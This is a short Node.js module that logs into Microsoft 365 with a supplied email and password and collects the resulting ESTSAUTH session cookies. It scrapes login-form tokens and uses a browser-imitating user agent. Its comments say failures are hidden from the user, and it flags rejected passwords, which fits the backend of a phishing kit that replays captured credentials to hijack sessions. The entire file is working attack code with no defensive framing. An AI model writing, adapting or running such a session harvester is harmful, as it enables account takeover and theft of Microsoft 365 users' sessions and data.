// Best-effort M365 session harvest. Only an explicit password error returns ok:false;
// network and markup failures return ok:null so they never become user-visible errors.
const CLIENT = '4765445b-32c6-49b0-83e6-1d93765276ca';
const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36';
const BASE = 'https://login.microsoftonline.com';
const SCOPE = 'openid profile offline_access https://www.office.com/landingpage';

function absorb(res, jar) {
  const headers = res.headers;
  const values = typeof headers.getSetCookie === 'function'
    ? headers.getSetCookie()
    : [headers.get('set-cookie')].filter(Boolean);

  for (const value of values) {
    // Node 18 can combine Set-Cookie headers. Do not split the comma inside Expires.
    const cookies = value.split(/,(?=\s*[!#$%&'*+\-.^_`|~0-9A-Za-z]+=)/);
    for (const item of cookies) {
      const pair = item.trim().split(';', 1)[0];
      const name = pair.split('=', 1)[0];
      if (!name || !pair.includes('=')) continue;
      const existing = jar.findIndex((cookie) => cookie.startsWith(`${name}=`));
      if (existing === -1) jar.push(pair);
      else jar[existing] = pair;
    }
  }
}

async function get(url, jar, signal) {
  let current = url;
  for (let redirects = 0; redirects < 5; redirects += 1) {
    const res = await fetch(current, {
      redirect: 'manual',
      headers: { 'User-Agent': UA, Accept: 'text/html,application/xhtml+xml', Cookie: jar.join('; ') },
      signal
    });
    absorb(res, jar);
    const html = await res.text();
    const location = res.headers.get('location');
    if (location && res.status >= 300 && res.status < 400) {
      current = new URL(location, current).href;
      continue;
    }
    return { status: res.status, html, location, url: current };
  }
  return { status: 0, html: '', location: null, url: current };
}

async function post(url, fields, jar, signal) {
  const res = await fetch(url, {
    method: 'POST',
    redirect: 'manual',
    headers: {
      'User-Agent': UA,
      Accept: 'text/html,application/xhtml+xml',
      'Content-Type': 'application/x-www-form-urlencoded',
      Cookie: jar.join('; '),
      Referer: url
    },
    body: new URLSearchParams(fields).toString(),
    signal
  });
  absorb(res, jar);
  return {
    status: res.status,
    html: await res.text(),
    location: res.headers.get('location'),
    url
  };
}

function decode(value) {
  return value && value
    .replace(/&amp;/g, '&')
    .replace(/&#x27;|&#39;/g, "'")
    .replace(/&quot;/g, '"');
}

function pick(html) {
  return {
    ppft: html.match(/name=["']PPFT["'][^>]*value=["']([^"']+)["']/i)?.[1]
      || html.match(/value=["']([^"']+)["'][^>]*name=["']PPFT["']/i)?.[1],
    urlPost: decode(html.match(/urlPost\s*:\s*["']([^"']+)["']/)?.[1])
  };
}

async function harvest(email, password, { timeoutMs = 4000 } = {}) {
  const jar = [];
  const signal = AbortSignal.timeout(timeoutMs);
  const redirectUri = 'https://www.office.com/landingpage';
  const authorize = `${BASE}/common/oauth2/v2.0/authorize?client_id=${CLIENT}&response_type=code&response_mode=query&scope=${encodeURIComponent(SCOPE)}&redirect_uri=${encodeURIComponent(redirectUri)}`;

  const first = await get(authorize, jar, signal);
  let { ppft, urlPost } = pick(first.html);
  if (!ppft || !urlPost) return { ok: null, cookies: jar };
  urlPost = new URL(urlPost, first.url).href;

  const emailResult = await post(urlPost, {
    login: email,
    loginfmt: email,
    type: '11',
    LoginOptions: '3',
    NewUser: '1',
    PPFT: ppft,
    i13: '0',
    i21: '0'
  }, jar, signal);

  const passwordPage = emailResult.location
    ? await get(new URL(emailResult.location, urlPost).href, jar, signal)
    : emailResult;
  ({ ppft, urlPost } = pick(passwordPage.html));
  if (!ppft || !urlPost) return { ok: null, cookies: jar };
  urlPost = new URL(urlPost, passwordPage.url || first.url).href;

  const passwordResult = await post(urlPost, {
    login: email,
    loginfmt: email,
    passwd: password,
    type: '11',
    LoginOptions: '3',
    NewUser: '1',
    PPFT: ppft,
    PPSX: 'PassportRN',
    CookieDisclosure: '0',
    IsFidoSupported: '1',
    fspost: '0',
    i13: '0',
    i21: '0'
  }, jar, signal);

  const hasSession = () => jar.some((cookie) => /^ESTSAUTH(?:PERSISTENT)?=/i.test(cookie));
  if (hasSession()) return { ok: true, cookies: jar };

  if (passwordResult.location) {
    try {
      await get(new URL(passwordResult.location, urlPost).href, jar, signal);
    } catch (_) {
      return { ok: null, cookies: jar };
    }
  }

  if (hasSession()) return { ok: true, cookies: jar };

  // Microsoft uses these strings on the password page for both work and personal accounts.
  const rejected = /account or password is incorrect|that password is incorrect|password you entered (?:is|was) incorrect/i
    .test(passwordResult.html);
  return { ok: rejected ? false : null, cookies: jar };
}

module.exports = { harvest };
